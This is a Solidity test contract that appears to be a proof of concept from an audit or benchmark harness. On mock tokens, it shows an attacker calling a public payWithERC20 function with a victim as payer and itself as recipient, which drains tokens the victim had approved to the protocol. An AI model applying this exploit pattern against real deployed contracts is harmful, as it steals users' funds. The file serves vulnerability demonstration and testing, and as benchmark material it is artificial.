// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L05_r1 is ExhibitHarness {
    address victim;
    address attacker;
    uint256 constant AMOUNT = 100e18;

    function exploit() internal override {
        victim = address(0xBEEF);
        attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves protocol for fee payments
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attack: attacker calls public payWithERC20 with victim as payer, attacker as recipient
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), AMOUNT, victim, attacker);

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        assertEq(victimBefore - victimAfter, AMOUNT, "victim did not lose funds");
        assertEq(attackerAfter - attackerBefore, AMOUNT, "attacker did not gain funds");
    }
}
